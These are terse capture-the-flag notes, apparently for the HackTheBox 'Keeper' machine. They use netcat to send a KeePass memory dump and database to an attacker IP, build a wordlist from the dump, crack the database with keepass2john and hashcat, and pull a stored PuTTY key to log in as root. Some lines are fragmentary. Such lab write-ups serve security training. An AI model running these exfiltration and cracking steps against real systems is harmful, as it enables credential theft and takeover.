

lnorgaard@keeper:~$ nc 10.10.14.107 4444 < KeePassDumpFull.dmp
lnorgaard@keeper:~$ nc 10.10.14.107 4444 < passcodes.kdbx


keepass-dump-extractor KeePass.DMP -f all > wordlist.txt

keepass2john passwords.kdbx > passwords.kdbx.hash
hashcat -m 13400 --username passwords.kdbx.hash wordlist.txt


sudo apt-get install kpcli -y kpcli

cd Network ls show 0 -f

kpcli:/passcodes/Network> ls
=== Entries ===
0. keeper.htb (Ticketing Server)                                          
1. $(pwd)                                                                 
2. Ticketing System                                                       
kpcli:/passcodes/Network> show 1
 copy key make

└─$ puttygen key -O private-openssh -o id_rsa
login as root 

